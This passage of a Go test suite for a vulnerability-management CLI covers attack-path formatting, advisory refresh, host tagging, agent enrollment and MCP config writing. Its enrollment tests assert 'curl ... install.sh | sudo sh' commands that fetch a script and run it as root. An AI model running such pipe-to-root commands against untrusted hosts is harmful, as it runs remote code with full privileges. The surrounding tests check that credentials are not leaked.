	}
	query := reqs[len(reqs)-1].RawQuery
	for _, want := range []string{"limit=5", "severity=high", "tag=env%3Dprod"} {
		requireContains(t, query, want)
	}

	code, out, _ = h.run(append([]string{"paths", "explain", "prod-api-1"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "prod-api-1")
	requireContains(t, out, "Posture Score: 68")
	requireContains(t, out, "Risk Level:")
	requireContains(t, out, "Externally reachable service with a known CVE.")
	requireContains(t, out, "Upgrade openssh-server to 9.8p1")
	requireContains(t, out, "Restrict port 443 to the load balancer")

	code, out, _ = h.run(append([]string{"paths", "explain", "prod-api-1", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"attack_paths"`)
	requireContains(t, out, `"top_remediation"`)

	if reqs := hub.requestsFor("/api/v1/hosts/hst_api1/risk-graph"); len(reqs) != 2 {
		t.Fatalf("risk-graph requests = %d, want 2", len(reqs))
	}

	for _, tc := range [][]string{
		{"paths", "explain"},
		{"paths", "explain", "a", "b"},
		{"paths", "unexpected"},
		{"paths", "--severity", "info"},
		{"paths", "--limit", "-1"},
	} {
		code, _, _ = h.run(append(tc, base...)...)
		if code != 2 {
			t.Errorf("%v exit code = %d, want 2", tc, code)
		}
	}
}

func TestAttackPathChainFormatting(t *testing.T) {
	t.Parallel()
	t.Run("topological order from scrambled ids", func(t *testing.T) {
		t.Parallel()
		path := models.AttackPath{
			Nodes: []models.GraphNode{
				{ID: "cve:UBUNTU-CVE-2024-6387", Kind: models.GraphNodeCVE, Label: "UBUNTU-CVE-2024-6387"},
				{ID: "host:hst_1", Kind: models.GraphNodeHost, Label: "web-01"},
				{ID: "internet", Kind: models.GraphNodeInternet, Label: "Internet"},
				{ID: "package:openssh", Kind: models.GraphNodePackage, Label: "openssh"},
				{ID: "port:tcp/22", Kind: models.GraphNodePort, Label: "22/tcp"},
				{ID: "service:sshd", Kind: models.GraphNodeService, Label: "sshd"},
			},
			Edges: []models.GraphEdge{
				{From: "internet", To: "port:tcp/22", Relation: models.GraphEdgeExposes},
				{From: "port:tcp/22", To: "service:sshd", Relation: models.GraphEdgeBinds},
				{From: "service:sshd", To: "host:hst_1", Relation: models.GraphEdgeRuns},
				{From: "host:hst_1", To: "package:openssh", Relation: models.GraphEdgeDependsOn},
				{From: "package:openssh", To: "cve:UBUNTU-CVE-2024-6387", Relation: models.GraphEdgeVulnerableTo},
			},
		}
		want := "Internet -> 22/tcp -> sshd -> web-01 -> openssh -> UBUNTU-CVE-2024-6387"
		if got := attackPathChain(path); got != want {
			t.Fatalf("chain = %q, want %q", got, want)
		}
	})

	t.Run("many cves collapse", func(t *testing.T) {
		t.Parallel()
		nodes := []models.GraphNode{
			{ID: "internet", Kind: models.GraphNodeInternet, Label: "Internet"},
			{ID: "host:hst_1", Kind: models.GraphNodeHost, Label: "web-01"},
			{ID: "package:openssh", Kind: models.GraphNodePackage, Label: "openssh"},
		}
		edges := []models.GraphEdge{
			{From: "internet", To: "host:hst_1", Relation: models.GraphEdgeExposes},
			{From: "host:hst_1", To: "package:openssh", Relation: models.GraphEdgeDependsOn},
		}
		for i := 1; i <= 14; i++ {
			id := fmt.Sprintf("CVE-2024-%04d", i)
			nodes = append(nodes, models.GraphNode{ID: "cve:" + id, Kind: models.GraphNodeCVE, Label: id})
			edges = append(edges, models.GraphEdge{From: "package:openssh", To: "cve:" + id, Relation: models.GraphEdgeVulnerableTo})
		}
		chain := attackPathChain(models.AttackPath{Nodes: nodes, Edges: edges})
		want := "Internet -> web-01 -> openssh -> 14 CVEs (CVE-2024-0001, +13 more)"
		if chain != want {
			t.Fatalf("chain = %q, want %q", chain, want)
		}
	})

	t.Run("runtime signals compact and deduplicate", func(t *testing.T) {
		t.Parallel()
		duplicate := models.AttackPath{
			Nodes: []models.GraphNode{
				{ID: "internet", Kind: models.GraphNodeInternet, Label: "Internet"},
				{ID: "host:hst_1", Kind: models.GraphNodeHost, Label: "web-01"},
				{ID: "runtime_signal:a", Kind: models.GraphNodeRuntimeSignal, Label: "Correlated agentic attack chain detected"},
				{ID: "runtime_signal:b", Kind: models.GraphNodeRuntimeSignal, Label: "Correlated agentic attack chain detected"},
			},
			Edges: []models.GraphEdge{
				{From: "internet", To: "host:hst_1", Relation: models.GraphEdgeExposes},
				{From: "host:hst_1", To: "runtime_signal:a", Relation: models.GraphEdgeProbedBy},
				{From: "host:hst_1", To: "runtime_signal:b", Relation: models.GraphEdgeProbedBy},
			},
		}
		got := attackPathChain(duplicate)
		want := "Internet -> web-01 -> Correlated agentic attack chain detected"
		if got != want {
			t.Fatalf("chain = %q, want %q", got, want)
		}

		distinct := models.AttackPath{
			Nodes: []models.GraphNode{
				{ID: "internet", Kind: models.GraphNodeInternet, Label: "Internet"},
				{ID: "host:hst_1", Kind: models.GraphNodeHost, Label: "web-01"},
				{ID: "runtime_signal:a", Kind: models.GraphNodeRuntimeSignal, Label: "Alpha signal"},
				{ID: "runtime_signal:b", Kind: models.GraphNodeRuntimeSignal, Label: "Beta signal"},
				{ID: "runtime_signal:c", Kind: models.GraphNodeRuntimeSignal, Label: "Gamma signal"},
			},
			Edges: []models.GraphEdge{
				{From: "internet", To: "host:hst_1", Relation: models.GraphEdgeExposes},
				{From: "host:hst_1", To: "runtime_signal:a", Relation: models.GraphEdgeProbedBy},
				{From: "host:hst_1", To: "runtime_signal:b", Relation: models.GraphEdgeProbedBy},
				{From: "host:hst_1", To: "runtime_signal:c", Relation: models.GraphEdgeProbedBy},
			},
		}
		got = attackPathChain(distinct)
		want = "Internet -> web-01 -> Alpha signal (+2 more signals)"
		if got != want {
			t.Fatalf("chain = %q, want %q", got, want)
		}
	})
}

func TestAdvisoriesRefreshCommand(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"advisories", "refresh"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Advisory refresh complete")
	requireContains(t, out, "Hosts evaluated:  3")
	requireContains(t, out, "Packages checked: 42")
	requireContains(t, out, "KEV updated:      yes")
	requireContains(t, out, "New findings:     2")
	requireContains(t, out, "KEV promotions:   1")
	requireContains(t, out, "EPSS spikes:      1")
	requireContains(t, out, "Alerts triggered: 4")
	requireContains(t, out, "Wakeups triggered: 2")

	code, out, _ = h.run(append([]string{"advisories", "refresh", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"hosts_evaluated": 3`)
	requireContains(t, out, `"kev_modified": true`)

	for _, tc := range [][]string{{"advisories"}, {"advisories", "bogus"}} {
		code, _, errOut := h.run(append(tc, base...)...)
		if code != 2 {
			t.Errorf("%v exit code = %d, want 2", tc, code)
		}
		requireContains(t, errOut, "vulnfrog advisories refresh")
	}
}

func TestPolicyDefaultAlertSeverity(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"policy", "set", "--alert-severity", " Critical ", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)

	var update map[string]any
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/policy"), &update); err != nil {
		t.Fatalf("decode policy update: %v", err)
	}
	if update["default_alert_severity"] != string(models.SeverityCritical) {
		t.Fatalf("default_alert_severity = %v, want critical", update["default_alert_severity"])
	}

	code, out, _ = h.run(append([]string{"policy", "get"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Default alert severity: critical")

	code, _, errOut := h.run(append([]string{"policy", "set", "--alert-severity", "info"}, base...)...)
	requireCode(t, code, 2)
	requireContains(t, errOut, "invalid --alert-severity")
}

func TestMinSeverityDefaultsToWorkspacePolicy(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, _, _ := h.run(append([]string{"alert", "create", "--name", "hook", "--type", "webhook",
		"--webhook-url", "https://hooks.example/x", "--json"}, base...)...)
	requireCode(t, code, 0)
	var alertBody map[string]any
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/alert-channels"), &alertBody); err != nil {
		t.Fatalf("decode alert body: %v", err)
	}
	if v, ok := alertBody["min_severity"]; !ok || v != "" {
		t.Fatalf("alert min_severity = %#v (present=%t), want empty", v, ok)
	}

	code, _, _ = h.run(append([]string{"wakeup", "create", "--name", "hook", "--type", "hermes",
		"--target-url", "https://hermes.example/hook", "--json"}, base...)...)
	requireCode(t, code, 0)
	var wakeupBody map[string]any
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/wakeups"), &wakeupBody); err != nil {
		t.Fatalf("decode wakeup body: %v", err)
	}
	if v, ok := wakeupBody["min_severity"]; !ok || v != "" {
		t.Fatalf("wakeup min_severity = %#v (present=%t), want empty", v, ok)
	}

	for _, tc := range [][]string{
		{"alert", "create", "--name", "hook", "--type", "webhook", "--webhook-url", "https://hooks.example/x", "--min-severity", "bogus"},
		{"wakeup", "create", "--name", "hook", "--type", "hermes", "--target-url", "https://hermes.example/hook", "--min-severity", "bogus"},
	} {
		code, _, errOut := h.run(append(tc, base...)...)
		if code != 2 {
			t.Errorf("%v exit code = %d, want 2", tc, code)
		}
		requireContains(t, errOut, "invalid --min-severity")
	}
}

func TestWakeupRepeatMode(t *testing.T) {
	hub := newTestHub(t)
	hub.upsertWakeup = models.AgentWakeup{ID: "wkp_once", Name: "once", TargetType: models.WakeupTargetHermes,
		Enabled: true, MinSeverity: models.SeverityHigh, RepeatMode: models.WakeupRepeatOnce,
		Config: map[string]string{"url": "https://hermes.example/hook"}}
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"wakeup", "create", "--name", "once", "--type", "hermes",
		"--target-url", "https://hermes.example/hook", "--repeat-mode", "once"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Repeat:")
	requireContains(t, out, "once")

	var body struct {
		RepeatMode string `json:"repeat_mode"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/wakeups"), &body); err != nil {
		t.Fatalf("decode wakeup body: %v", err)
	}
	if body.RepeatMode != models.WakeupRepeatOnce {
		t.Fatalf("repeat_mode = %q, want once", body.RepeatMode)
	}

	code, out, _ = h.run(append([]string{"wakeup", "list"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "REPEAT")
	requireContains(t, out, models.WakeupRepeatCooldown)

	code, _, errOut := h.run(append([]string{"wakeup", "create", "--name", "bad", "--type", "hermes",
		"--target-url", "https://hermes.example/hook", "--repeat-mode", "always"}, base...)...)
	requireCode(t, code, 2)
	requireContains(t, errOut, "invalid --repeat-mode")
}

func TestHostTagCommandsAndFilters(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"hosts", "--tag", "env=prod"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "prod-api-1")
	requireContains(t, out, "env=prod")
	requireContains(t, out, "TAGS")
	requireNotContains(t, out, "db-internal")
	reqs := hub.requestsFor("/api/v1/hosts")
	params, err := url.ParseQuery(reqs[len(reqs)-1].RawQuery)
	if err != nil {
		t.Fatalf("parse hosts query: %v", err)
	}
	if got := params["tag"]; len(got) != 1 || got[0] != "env=prod" {
		t.Fatalf("hosts tag filter = %v, want [env=prod]", got)
	}

	code, out, _ = h.run(append([]string{"hosts", "--tag", "role"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "prod-api-1")
	requireNotContains(t, out, "db-internal")

	code, out, _ = h.run(append([]string{"host", "tag", "prod-api-1", "env=staging", "owner=sec"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Tags updated for prod-api-1")
	requireContains(t, out, "env=staging")
	requireContains(t, out, "owner=sec")
	var patchBody struct {
		Set   map[string]string `json:"set"`
		Unset []string          `json:"unset"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/hosts/hst_api1/tags"), &patchBody); err != nil {
		t.Fatalf("decode host tag body: %v", err)
	}
	if patchBody.Set["env"] != "staging" || patchBody.Set["owner"] != "sec" || patchBody.Unset != nil {
		t.Fatalf("host tag body = %+v", patchBody)
	}

	code, out, _ = h.run("host", "--url", hub.url(), "--key", "test-key", "tag", "prod-api-1", "tier=web", "--json")
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"tier": "web"`)

	code, out, untagErr := h.run(append([]string{"host", "untag", "prod-api-1", "owner", "tier", "--json"}, base...)...)
	if code != 0 {
		t.Fatalf("untag exit code = %d, stderr: %s", code, untagErr)
	}
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	var untagBody struct {
		Unset []string          `json:"unset"`
		Tags  map[string]string `json:"tags"`
	}
	if err := json.Unmarshal([]byte(out), &untagBody); err != nil {
		t.Fatalf("decode untag output: %v", err)
	}
	if len(untagBody.Unset) != 2 || untagBody.Unset[0] != "owner" || untagBody.Unset[1] != "tier" {
		t.Fatalf("untag keys = %v", untagBody.Unset)
	}
	if _, ok := untagBody.Tags["owner"]; ok {
		t.Fatalf("owner tag was not removed: %v", untagBody.Tags)
	}

	code, out, _ = h.run(append([]string{"host", "prod-api-1"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Tags:")
	requireContains(t, out, "env=staging")

	for _, tc := range [][]string{
		{"host", "tag", "prod-api-1", "bad key=x"},
		{"host", "tag", "prod-api-1"},
		{"host", "untag", "prod-api-1", "bad key"},
		{"host", "untag", "prod-api-1"},
	} {
		code, _, _ = h.run(append(tc, base...)...)
		if code != 2 {
			t.Errorf("%v exit code = %d, want 2", tc, code)
		}
	}
}

func TestTagFiltersOnFindingsComplianceCrypto(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"findings", "--tag", "env=prod", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)

	code, out, _ = h.run(append([]string{"compliance", "summary", "--tag", "env=prod", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)

	code, _, _ = h.run(append([]string{"compliance", "poam", "--tag", "env=prod"}, base...)...)
	requireCode(t, code, 0)

	code, _, _ = h.run(append([]string{"crypto", "--tag", "env=prod", "--json"}, base...)...)
	requireCode(t, code, 0)

	for _, tc := range []struct {
		path string
		run  []string
	}{
		{"/api/v1/findings", []string{"findings", "--tag", "env=prod"}},
		{"/api/v1/compliance/summary", []string{"compliance", "summary", "--tag", "env=prod"}},
		{"/api/v1/compliance/poam.csv", []string{"compliance", "poam", "--tag", "env=prod"}},
		{"/api/v1/crypto", []string{"crypto", "--tag", "env=prod"}},
	} {
		reqs := hub.requestsFor(tc.path)
		if len(reqs) == 0 {
			t.Fatalf("%v made no request to %s", tc.run, tc.path)
		}
		params, err := url.ParseQuery(reqs[len(reqs)-1].RawQuery)
		if err != nil {
			t.Fatalf("parse %s query: %v", tc.path, err)
		}
		if got := params["tag"]; len(got) != 1 || got[0] != "env=prod" {
			t.Errorf("%s tag query = %v, want [env=prod]", tc.path, got)
		}
	}

	for _, tc := range [][]string{
		{"findings", "--tag", "bad key=x"},
		{"compliance", "--tag", "bad key=x"},
		{"crypto", "--tag", "bad key=x"},
	} {
		code, _, _ = h.run(append(tc, base...)...)
		if code != 2 {
			t.Errorf("%v exit code = %d, want 2", tc, code)
		}
	}
}

func TestEnrollCommandGeneration(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	httpCurl := "curl -fsSL --proto '=http,https' --proto-redir '=https' '" + hub.url() + "/install.sh'"
	code, out, _ := h.run(append([]string{"enroll", "command", "--enable-logs", "--enable-ebpf",
		"--canary-path", "/etc/a b", "--fim-path", "/etc/passwd", "--tag", "env=prod", "--tag", "edge"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, httpCurl+" | sudo sh -s -- --pair --workspace 'ws_default'")
	requireContains(t, out, "--enable-logs")
	requireContains(t, out, "--enable-ebpf")
	requireContains(t, out, "--canary-path '/etc/a b'")
	requireContains(t, out, "--fim-path '/etc/passwd'")
	requireContains(t, out, "--tag 'edge' --tag 'env=prod'")
	requireNotContains(t, out, "VULNFROG_ENROLL_TOKEN")

	code, out, _ = h.run(append([]string{"enroll", "command", "--workspace", "ws_team"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, httpCurl)
	requireContains(t, out, "sudo sh -s -- --pair --workspace 'ws_team'")
	if got := len(hub.requestsFor("/api/v1/enrollment-tokens")); got != 0 {
		t.Fatalf("enroll command minted %d tokens, want 0", got)
	}

	code, out, _ = h.run(append([]string{"enroll", "command", "--tag", "env=prod", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"mode": "pair"`)
	requireContains(t, out, `"server_url": `)
	requireContains(t, out, `"command": `)
	requireContains(t, out, `"tags"`)

	// Regression: --token must never emit --pair, with or without extra flags.
	code, out, _ = h.run(append([]string{"enroll", "command", "--token"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "export VULNFROG_ENROLL_TOKEN='vfe_secret_raw_token' && "+httpCurl+" | sudo --preserve-env=VULNFROG_ENROLL_TOKEN sh\n")
	requireNotContains(t, out, "--pair")
	requireNotContains(t, out, "-s --")

	code, out, _ = h.run(append([]string{"enroll", "command", "--token", "--label", "edge", "--ttl", "1h",
		"--tag", "env=prod"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "export VULNFROG_ENROLL_TOKEN='vfe_secret_raw_token' && "+httpCurl+" | sudo --preserve-env=VULNFROG_ENROLL_TOKEN sh -s -- --tag 'env=prod'")
	requireNotContains(t, out, "--pair")
	var tokenBody struct {
		Label      string `json:"label"`
		TTLMinutes int    `json:"ttl_minutes"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/enrollment-tokens"), &tokenBody); err != nil {
		t.Fatalf("decode enroll token body: %v", err)
	}
	if tokenBody.Label != "edge" || tokenBody.TTLMinutes != 60 {
		t.Fatalf("enroll token body = %+v", tokenBody)
	}

	for _, tc := range [][]string{
		{"enroll", "command", "--fim-path", "/etc/a\nb"},
		{"enroll", "command", "extra"},
		{"enroll", "command", "--tag", "bad key=x"},
	} {
		code, _, _ = h.run(append(tc, base...)...)
		if code != 2 {
			t.Errorf("%v exit code = %d, want 2", tc, code)
		}
	}
}

func TestEnrollCommandOriginOverrideDropsSavedCredentials(t *testing.T) {
	hubA := newTestHub(t)
	hubB := newTestHub(t)
	h := newCLI(t)
	if err := saveConfigFile(h.configPath, CLIConfig{ServerURL: hubA.url(), APIKey: "hub-a-secret", Workspace: "ws_hub_a"}); err != nil {
		t.Fatalf("save config: %v", err)
	}

	code, out, errOut := h.run("enroll", "command", "--url", hubB.url())
	requireCode(t, code, 0)
	if strings.TrimSpace(errOut) != "" {
		t.Fatalf("unexpected stderr: %s", errOut)
	}
	requireContains(t, out, "curl -fsSL --proto '=http,https' --proto-redir '=https' '"+hubB.url()+"/install.sh'")
	requireNotContains(t, out, "ws_hub_a")

	if n := len(hubA.requestsFor("/api/v1/auth/me")); n != 0 {
		t.Fatalf("hubA received %d auth/me requests, want 0", n)
	}
	hubB.mu.Lock()
	authMeCount := 0
	for _, req := range hubB.requests {
		if req.Path == "/api/v1/auth/me" {
			authMeCount++
		}
		if req.Auth != "" {
			hubB.mu.Unlock()
			t.Fatalf("hubB received Authorization header %q on %s %s", req.Auth, req.Method, req.Path)
		}
	}
	hubB.mu.Unlock()
	if authMeCount != 0 {
		t.Fatalf("hubB received %d auth/me requests, want 0", authMeCount)
	}

	// Cross-origin redirect from hubA must never forward Authorization to hubB.
	redirectHub := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, hubB.url()+r.URL.Path, http.StatusFound)
	}))
	t.Cleanup(redirectHub.Close)
	code, _, errOut = h.run("enroll", "command", "--url", redirectHub.URL, "--key", "redirect-secret")
	if code == 0 {
		t.Fatal("enroll command followed cross-origin redirect")
	}
	requireContains(t, errOut, "cross-origin redirect")
	hubB.mu.Lock()
	defer hubB.mu.Unlock()
	for _, req := range hubB.requests {
		if req.Auth != "" {
			t.Fatalf("hubB received Authorization header %q after cross-origin redirect", req.Auth)
		}
	}
}

func TestEnrollCommandWorkspaceResolution(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)

	code, out, _ := h.run("enroll", "command", "--workspace", "Pairing Team", "--url", hub.url(), "--key", "test-key")
	requireCode(t, code, 0)
	requireContains(t, out, "sudo sh -s -- --pair --workspace 'ws_pairing_team'")
	meReqs := hub.requestsFor("/api/v1/auth/me")
	if len(meReqs) != 1 || meReqs[0].Workspace != "Pairing Team" {
		t.Fatalf("auth/me requests = %+v", meReqs)
	}

	hub.mu.Lock()
	hub.authMeFail = true
	hub.mu.Unlock()
	code, _, errOut := h.run("enroll", "command", "--url", hub.url(), "--key", "test-key")
	if code == 0 {
		t.Fatal("enroll command succeeded when auth/me failed")
	}
	requireContains(t, errOut, "resolve workspace")
}

func TestEnrollCommandTokenModeSkipsWorkspaceValidation(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)

	code, out, _ := h.run("enroll", "command", "--token", "--workspace", "Pairing Team", "--url", hub.url(), "--key", "test-key")
	requireCode(t, code, 0)
	requireContains(t, out, "VULNFROG_ENROLL_TOKEN=")
	requireNotContains(t, out, "--pair")
	requireNotContains(t, out, "--workspace")
	if n := len(hub.requestsFor("/api/v1/auth/me")); n != 0 {
		t.Fatalf("token mode called auth/me %d times, want 0", n)
	}
}

func TestEnrollCommandRejectsRemotePlaintextHTTP(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)

	code, _, errOut := h.run("enroll", "command", "--url", "http://remote.example.com", "--key", "test-key")
	if code == 0 {
		t.Fatal("enroll command accepted remote plaintext HTTP server URL")
	}
	requireContains(t, errOut, "plaintext HTTP")

	code, _, errOut = h.run("enroll", "create", "--url", "http://remote.example.com", "--key", "test-key", "--json")
	if code == 0 {
		t.Fatal("enroll create accepted remote plaintext HTTP server URL")
	}
	requireContains(t, errOut, "plaintext HTTP")

	code, out, _ := h.run("enroll", "command", "--url", "https://hub.example.com")
	requireCode(t, code, 0)
	requireContains(t, out, "curl -fsSL --proto '=https' --proto-redir '=https' 'https://hub.example.com/install.sh'")

	code, out, _ = h.run("enroll", "command", "--url", hub.url(), "--key", "test-key")
	requireCode(t, code, 0)
	requireContains(t, out, "curl -fsSL --proto '=http,https' --proto-redir '=https' '"+hub.url()+"/install.sh'")

	code, _, _ = h.run("enroll", "command", "--url", "https://hub.example.com", "--workspace", "bad ws")
	requireCode(t, code, 2)
}

func TestMCPConfigWriteJSONClients(t *testing.T) {
	h := newCLI(t)
	dir := t.TempDir()
	claudePath := filepath.Join(dir, "claude.json")
	original := `{"theme":"dark","mcpServers":{"other":{"url":"https://other.example/mcp"}}}`
	if err := os.WriteFile(claudePath, []byte(original), 0o644); err != nil {
		t.Fatalf("seed claude config: %v", err)
	}

	code, out, _ := h.run("mcp-config", "--client", "claude", "--auth", "api-key",
		"--url", "https://hub.example", "--key", "secret", "--write", "--path", claudePath, "--json")
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	var writeOut struct {
		Path       string `json:"path"`
		BackupPath string `json:"backup_path"`
		Written    bool   `json:"written"`
	}
	if err := json.Unmarshal([]byte(out), &writeOut); err != nil {
		t.Fatalf("decode write output: %v", err)
	}
	if !writeOut.Written || writeOut.Path != claudePath || writeOut.BackupPath != claudePath+".bak" {
		t.Fatalf("write output = %+v", writeOut)
	}
	backup, err := os.ReadFile(claudePath + ".bak")
	if err != nil {
		t.Fatalf("read backup: %v", err)
	}
	if string(backup) != original {
		t.Fatalf("backup did not preserve the original file: %s", backup)
	}
	backupInfo, err := os.Stat(claudePath + ".bak")
	if err != nil {
		t.Fatalf("stat backup: %v", err)
	}
	if perm := backupInfo.Mode().Perm(); perm != 0o600 {
		t.Fatalf("backup permissions = %o, want 600", perm)
	}

	var claude map[string]any
	raw, err := os.ReadFile(claudePath)
	if err != nil {
		t.Fatalf("read claude config: %v", err)
	}
	if err := json.Unmarshal(raw, &claude); err != nil {
		t.Fatalf("decode merged claude config: %v", err)
	}
	if claude["theme"] != "dark" {
		t.Fatalf("unrelated top-level key was not preserved: %v", claude)
	}
	servers := claude["mcpServers"].(map[string]any)
	if _, ok := servers["other"]; !ok {
		t.Fatalf("unrelated MCP server was not preserved: %v", servers)
	}
	vulnfrog := servers["vulnfrog"].(map[string]any)
	if vulnfrog["type"] != "http" || vulnfrog["url"] != "https://hub.example/mcp" {
		t.Fatalf("claude vulnfrog entry = %v", vulnfrog)
	}
	headers := vulnfrog["headers"].(map[string]any)
	if headers["Authorization"] != "Bearer secret" {
		t.Fatalf("claude auth header = %v", headers)
	}

	openPath := filepath.Join(dir, "opencode.json")
	if err := os.WriteFile(openPath, []byte(`{"theme":"dark","mcp":{"other":{"type":"remote","url":"https://other.example/mcp"}}}`), 0o600); err != nil {
		t.Fatalf("seed opencode config: %v", err)
	}
	code, _, _ = h.run("mcp-config", "--client", "opencode", "--url", "https://hub.example", "--write", "--path", openPath)
	requireCode(t, code, 0)
	var openConfig map[string]any
	raw, err = os.ReadFile(openPath)
	if err != nil {
		t.Fatalf("read opencode config: %v", err)
	}
	if err := json.Unmarshal(raw, &openConfig); err != nil {
		t.Fatalf("decode merged opencode config: %v", err)
	}
	if openConfig["theme"] != "dark" {
		t.Fatalf("opencode theme was not preserved: %v", openConfig)
	}
	mcpServers := openConfig["mcp"].(map[string]any)
	if _, ok := mcpServers["other"]; !ok {
		t.Fatalf("opencode unrelated server was not preserved: %v", mcpServers)
	}
	entry := mcpServers["vulnfrog"].(map[string]any)
	if entry["type"] != "remote" || entry["enabled"] != true || entry["url"] != "https://hub.example/mcp" {
		t.Fatalf("opencode vulnfrog entry = %v", entry)
	}

	invalidPath := filepath.Join(dir, "invalid.json")
	if err := os.WriteFile(invalidPath, []byte(`{broken`), 0o600); err != nil {
		t.Fatalf("seed invalid config: %v", err)
	}
	code, _, errOut := h.run("mcp-config", "--client", "claude", "--url", "https://hub.example", "--write", "--path", invalidPath)
	requireCode(t, code, 1)
	requireContains(t, errOut, "invalid JSON")
	raw, err = os.ReadFile(invalidPath)
	if err != nil {
		t.Fatalf("read invalid config: %v", err)
	}
	if string(raw) != `{broken` {
		t.Fatalf("invalid config was overwritten: %s", raw)
	}
	if _, err := os.Stat(invalidPath + ".bak"); !os.IsNotExist(err) {
		t.Fatalf("backup should not be created for invalid JSON (err=%v)", err)
	}

	nonObjPath := filepath.Join(dir, "nonobj.json")
	if err := os.WriteFile(nonObjPath, []byte(`{"mcpServers":["bad"]}`), 0o600); err != nil {
		t.Fatalf("seed non-object config: %v", err)
	}
	code, _, errOut = h.run("mcp-config", "--client", "claude", "--url", "https://hub.example", "--write", "--path", nonObjPath)
	requireCode(t, code, 1)
	requireContains(t, errOut, "not a JSON object")
}

func TestMCPConfigT3Code(t *testing.T) {
	h := newCLI(t)
	url := "https://vulnfrog.example.com"
	key := "vf_secret_should_not_leak"

	type t3Snippet struct {
		Name   string `json:"name"`
		Server struct {
			Enabled bool              `json:"enabled"`
			Command string            `json:"command"`
			Args    []string          `json:"args"`
			URL     string            `json:"url"`
			Headers map[string]string `json:"headers"`
			Env     map[string]string `json:"env"`
		} `json:"server"`
	}
	decode := func(out string) (string, string, t3Snippet) {
		t.Helper()
		requireValidJSON(t, out)
		var res struct {
			Client    string `json:"client"`
			Auth      string `json:"auth"`
			Transport string `json:"transport"`
			MCPURL    string `json:"mcp_url"`
			Snippet   string `json:"snippet"`
		}
		if err := json.Unmarshal([]byte(out), &res); err != nil {
			t.Fatalf("decode output: %v", err)
		}
		if res.Client != "t3-code" || res.Auth != "oauth" || res.MCPURL != url+"/mcp" {
			t.Fatalf("meta = %+v", res)
		}
		var snippet t3Snippet
		if err := json.Unmarshal([]byte(res.Snippet), &snippet); err != nil {
			t.Fatalf("decode snippet: %v", err)
		}
		return res.Transport, res.Snippet, snippet
	}

	for _, alias := range []string{"t3-code", "t3", "t3code"} {
		code, out, _ := h.run("mcp-config", "--client", alias, "--url", url, "--json")
		requireCode(t, code, 0)
		transport, _, snippet := decode(out)
		if transport != "stdio" {
			t.Fatalf("%s default transport = %q, want stdio", alias, transport)
		}
		if snippet.Name != "vulnfrog" || !snippet.Server.Enabled || snippet.Server.Command != "vulnfrog" || len(snippet.Server.Args) != 1 || snippet.Server.Args[0] != "mcp" {
			t.Fatalf("%s stdio payload = %+v", alias, snippet)
		}
		if snippet.Server.URL != "" || len(snippet.Server.Headers) != 0 {
			t.Fatalf("%s stdio payload should not include http fields: %+v", alias, snippet)
		}
	}

	code, out, _ := h.run("mcp-config", "--client", "t3-code", "--transport", "http", "--url", url, "--json")
	requireCode(t, code, 0)
	transport, _, snippet := decode(out)
	if transport != "http" {
		t.Fatalf("explicit transport = %q, want http", transport)
	}
	if snippet.Server.Enabled != true || snippet.Server.URL != url+"/mcp" || len(snippet.Server.Headers) != 0 {
		t.Fatalf("http payload = %+v", snippet)
	}

	code, out, _ = h.run("mcp-config", "--client", "t3-code", "--auth", "api-key", "--url", url, "--key", key)
	requireCode(t, code, 0)
	requireContains(t, out, "t3_mcp_server_update")
	requireContains(t, out, "Bearer ${VULNFROG_API_KEY}")
	requireNotContains(t, out, key)

	code, out, _ = h.run("mcp-config", "--client", "t3-code", "--auth", "api-key", "--transport", "stdio", "--url", url, "--key", key)
	requireCode(t, code, 0)
